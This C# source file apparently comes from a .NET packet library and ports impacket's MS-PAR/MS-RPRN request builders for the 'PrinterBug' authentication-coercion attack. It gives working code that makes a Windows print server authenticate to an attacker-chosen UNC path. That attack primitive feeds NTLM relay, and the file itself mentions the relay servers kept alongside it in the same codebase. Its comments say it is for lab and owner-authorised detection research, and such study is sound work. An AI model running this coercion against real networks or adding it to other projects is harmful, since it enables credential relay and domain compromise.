using System;

namespace DotNetPacket.Protocols.Dcerpc;

/// <summary>
/// MS-PAR (Print System Asynchronous Remote Protocol) authentication-<b>coercion</b>
/// request-body builders: the async-spooler "PrinterBug" / SpoolSample path.
///
/// Faithful port of the REQUEST side of impacket <c>dcerpc.v5.par</c>
/// (<c>hRpcAsyncOpenPrinter</c> -&gt; <c>RpcAsyncOpenPrinter</c>, <c>opnum = 0</c>) and of the
/// change-notification trigger. impacket 0.13.1 ships the <c>...RemoteFindFirstPrinterChangeNotificationEx</c>
/// struct only in <c>dcerpc.v5.rprn</c> (<c>RpcRemoteFindFirstPrinterChangeNotificationEx</c> /
/// <c>hRpcRemoteFindFirstPrinterChangeNotificationEx</c>, <c>opnum = 65</c>); <c>par.py</c> mirrors
/// rprn's <c>RPC_V2_NOTIFY_OPTIONS</c>/<c>RPC_V2_NOTIFY_OPTIONS_TYPE</c> structures, so the rprn
/// struct is the exact byte oracle for the trigger body and the NDR body is identical over either
/// interface.
///
/// <para>MS-PAR interface UUID <c>76F03F96-CDFD-44FC-A22C-64950A001209</c> v1.0
/// (<c>par.py MSRPC_UUID_PAR</c>), reached over <c>ncacn_ip_tcp</c> (EPM-resolved dynamic port on
/// TCP/135) or the <c>\pipe\spoolss</c> named pipe.</para>
///
/// <para>This is the authentication-coercion trigger: a print server told to open a remote
/// printer-change notification whose callback (<c>pszLocalMachine</c>) is a UNC path authenticates
/// back to that path (the "PrinterBug"). <b>LAB / OWNER-AUTHORISED detection research only</b> —
/// same class as the ntlmrelayx relay servers already in-tree; request-side only, no evasion.</para>
///
/// <para>Produces only the NDR request body; a caller drives bind/call with
/// <see cref="DcerpcPipe"/> at the opnum named on each method. No invented divergence beyond the
/// repo-wide <see cref="NdrWriter"/> sequential referent-id scheme (impacket uses heap-derived
/// random referent ids; see <c>ParTests</c>).</para>
/// </summary>
public static class Par
{
    /// <summary>
    /// MS-PAR abstract syntax (par.py <c>MSRPC_UUID_PAR</c>). The async print system is reached over
    /// <c>ncacn_ip_tcp</c> (dynamic port resolved through the endpoint mapper) or <c>\pipe\spoolss</c>.
    /// </summary>
    public static readonly DcerpcInterface Interface =
        new("par", new Guid("76f03f96-cdfd-44fc-a22c-64950a001209"), 1, 0, "spoolss");

    /// <summary>RpcAsyncOpenPrinter opnum (par.py <c>RpcAsyncOpenPrinter.opnum</c>, MS-PAR 3.1.4.1.1).</summary>
    public const ushort OpnumRpcAsyncOpenPrinter = 0;

    /// <summary>
    /// RemoteFindFirstPrinterChangeNotificationEx opnum. impacket 0.13.1 defines this struct only in
    /// <c>rprn</c>, where <c>RpcRemoteFindFirstPrinterChangeNotificationEx.opnum = 65</c>
    /// (MS-RPRN 3.1.4.10.4); par.py mirrors its notify-options structures. The NDR request body is
    /// identical over either interface. Read from the oracle struct's <c>opnum</c> attribute (not guessed).
    /// </summary>
    public const ushort OpnumRemoteFindFirstPrinterChangeNotificationEx = 65;

    // --- 2.2.3.1 Access Values (par.py) ---

    /// <summary>SERVER_READ — the access level impacket's hRpcAsyncOpenPrinter requests by default.</summary>
    public const uint ServerRead = 0x00020002;

    /// <summary>SERVER_ALL_ACCESS.</summary>
    public const uint ServerAllAccess = 0x000F0003;

    /// <summary>PRINTER_ACCESS_USE.</summary>
    public const uint PrinterAccessUse = 0x00000008;

    // --- 2.2.3.6.1 Printer Change Flags for Use with a Printer Handle (par.py) ---

    /// <summary>PRINTER_CHANGE_SET_PRINTER.</summary>
    public const uint PrinterChangeSetPrinter = 0x00000002;

    /// <summary>PRINTER_CHANGE_DELETE_PRINTER.</summary>
    public const uint PrinterChangeDeletePrinter = 0x00000004;

    /// <summary>PRINTER_CHANGE_PRINTER.</summary>
    public const uint PrinterChangePrinter = 0x000000FF;

    /// <summary>PRINTER_CHANGE_ADD_JOB — the classic PrinterBug trigger flag (printerbug.py).</summary>
    public const uint PrinterChangeAddJob = 0x00000100;

    /// <summary>PRINTER_CHANGE_SET_JOB.</summary>
    public const uint PrinterChangeSetJob = 0x00000200;

    /// <summary>PRINTER_CHANGE_DELETE_JOB.</summary>
    public const uint PrinterChangeDeleteJob = 0x00000400;

    /// <summary>PRINTER_CHANGE_WRITE_JOB.</summary>
    public const uint PrinterChangeWriteJob = 0x00000800;

    /// <summary>PRINTER_CHANGE_JOB.</summary>
    public const uint PrinterChangeJob = 0x0000FF00;

    /// <summary>PRINTER_CHANGE_ALL.</summary>
    public const uint PrinterChangeAll = 0x7777FFFF;

    /// <summary>
    /// Builds the <c>RpcAsyncOpenPrinter</c> request body (opnum 0). Port of impacket
    /// <c>par.hRpcAsyncOpenPrinter</c> and the <c>RpcAsyncOpenPrinter</c> NDRCALL
    /// (<c>pPrinterName</c> STRING_HANDLE, <c>pDatatype</c> LPWSTR, <c>pDevModeContainer</c>
    /// DEVMODE_CONTAINER, <c>AccessRequired</c> DWORD, <c>pClientInfo</c> SPLCLIENT_CONTAINER).
    ///
    /// <para>Field population mirrors the helper: <c>pPrinterName</c> = the (NUL-terminated) server
    /// UNC, <c>pDatatype</c> = NULL, <c>pDevModeContainer.pDevMode</c> = NULL, <c>AccessRequired</c>
    /// defaulting to <c>SERVER_READ</c>. The helper requires <c>pClientInfo</c> to be non-NULL, so a
    /// Level-1 <c>SPLCLIENT_CONTAINER</c> is always emitted: <c>SPLCLIENT_INFO_1</c> with
    /// <c>pMachineName</c> = the client's UNC and the remaining fields caller-supplied (0 by default,
    /// <c>pUserName</c> optional).</para>
    /// </summary>
    /// <param name="printerName">Target server UNC (e.g. <c>\\TARGET\x</c>), WITHOUT a trailing NUL —
    /// the builder appends it, matching impacket's <c>checkNullString</c>.</param>
    /// <param name="clientMachineName">SPLCLIENT_INFO_1 pMachineName (the client's UNC), WITHOUT a
    /// trailing NUL — the builder appends it.</param>
    public static byte[] BuildAsyncOpenPrinterRequest(
        string printerName,
        string clientMachineName,
        uint accessRequired = ServerRead,
        string? clientUserName = null,
        uint buildNum = 0,
        uint majorVersion = 0,
        uint minorVersion = 0,
        ushort processorArchitecture = 0)
    {
        if (printerName is null) throw new ArgumentNullException(nameof(printerName));
        if (clientMachineName is null) throw new ArgumentNullException(nameof(clientMachineName));

        var ndr = new NdrWriter();
        ndr.WriteUniqueString(printerName);     // pPrinterName   STRING_HANDLE (LPWSTR, ref) -> 0x00020000 + inline WSTR
        ndr.WriteUniqueString(null);            // pDatatype      LPWSTR (NULL)

        // pDevModeContainer: DEVMODE_CONTAINER { cbBuf; pDevMode (NULL) }
        ndr.WriteUInt32(0);                     // cbBuf = 0
        ndr.WriteReferent(false);               // pDevMode PBYTE_ARRAY (NULL)

        ndr.WriteUInt32(accessRequired);        // AccessRequired

        // pClientInfo: SPLCLIENT_CONTAINER { Level; CLIENT_INFO_UNION } — Level 1 / tag 1.
        ndr.WriteUInt32(1);                     // Level = 1
        ndr.WriteUInt32(1);                     // CLIENT_INFO_UNION tag = 1
        ndr.WriteReferent(true);                // pClientInfo1 (SPLCLIENT_INFO_1 *) -> 0x00020004

        // SPLCLIENT_INFO_1 (referent of pClientInfo1): scalars + two embedded LPWSTR pointers
        // whose pointees are DEFERRED to the end of the struct, in pointer order.
        ndr.WriteUInt32(0);                             // dwSize = 0
        ndr.WriteReferent(true);                        // pMachineName (LPWSTR) -> 0x00020008
        ndr.WriteReferent(clientUserName != null);      // pUserName    (LPWSTR) -> NULL by default
        ndr.WriteUInt32(buildNum);                      // dwBuildNum
        ndr.WriteUInt32(majorVersion);                  // dwMajorVersion
        ndr.WriteUInt32(minorVersion);                  // dwMinorVersion
        ndr.WriteUInt16(processorArchitecture);         // wProcessorArchitecture (USHORT)

        // Deferred embedded-pointer pointees (NDR aligns the first to 4, zero-filled here where
        // impacket leaves heap fill 0xAB).
        ndr.WriteConformantVaryingString(clientMachineName); // pMachineName WSTR
        if (clientUserName != null)
        {
            ndr.WriteConformantVaryingString(clientUserName); // pUserName WSTR
        }

        return ndr.ToArray();
    }

    /// <summary>
    /// Builds the <c>RemoteFindFirstPrinterChangeNotificationEx</c> request body — the coercion
    /// trigger (opnum 65). Port of impacket <c>rprn.hRpcRemoteFindFirstPrinterChangeNotificationEx</c>
    /// and the <c>RpcRemoteFindFirstPrinterChangeNotificationEx</c> NDRCALL (<c>hPrinter</c>
    /// PRINTER_HANDLE, <c>fdwFlags</c> DWORD, <c>fdwOptions</c> DWORD, <c>pszLocalMachine</c> LPWSTR,
    /// <c>dwPrinterLocal</c> DWORD, <c>pOptions</c> PRPC_V2_NOTIFY_OPTIONS); par.py mirrors the same
    /// notify-options structures.
    ///
    /// <para><c>pszLocalMachine</c> is the UNC callback path the target is coerced to authenticate to;
    /// the helper raises if it is NULL. Field population mirrors the helper: <c>fdwOptions</c> = 0,
    /// <c>dwPrinterLocal</c> = 0, <c>pOptions</c> = NULL (the printerbug trigger shape, with
    /// <c>fdwFlags</c> typically <see cref="PrinterChangeAddJob"/>).</para>
    /// </summary>
    /// <param name="printerHandle">The 20-byte PRINTER_HANDLE returned by RpcAsyncOpenPrinter.</param>
    /// <param name="localMachine">UNC callback path (e.g. <c>\\LABHOST\x</c>), WITHOUT a trailing NUL —
    /// the builder appends it, matching impacket's <c>checkNullString</c>.</param>
    public static byte[] BuildRemoteFindFirstPrinterChangeNotificationExRequest(
        byte[] printerHandle,
        uint fdwFlags,
        string localMachine,
        uint fdwOptions = 0,
        uint dwPrinterLocal = 0)
    {
        if (printerHandle is null) throw new ArgumentNullException(nameof(printerHandle));
        if (printerHandle.Length != 20) throw new ArgumentException("PRINTER_HANDLE must be 20 bytes.", nameof(printerHandle));
        if (localMachine is null) throw new ArgumentNullException(nameof(localMachine));

        var ndr = new NdrWriter();
        ndr.WriteContextHandle(printerHandle);  // hPrinter PRINTER_HANDLE (20 bytes)
        ndr.WriteUInt32(fdwFlags);               // fdwFlags
        ndr.WriteUInt32(fdwOptions);             // fdwOptions
        ndr.WriteUniqueString(localMachine);     // pszLocalMachine LPWSTR (ref) -> 0x00020000 + inline WSTR
        ndr.WriteUInt32(dwPrinterLocal);         // dwPrinterLocal
        ndr.WriteReferent(false);                // pOptions PRPC_V2_NOTIFY_OPTIONS (NULL)

        return ndr.ToArray();
    }
}
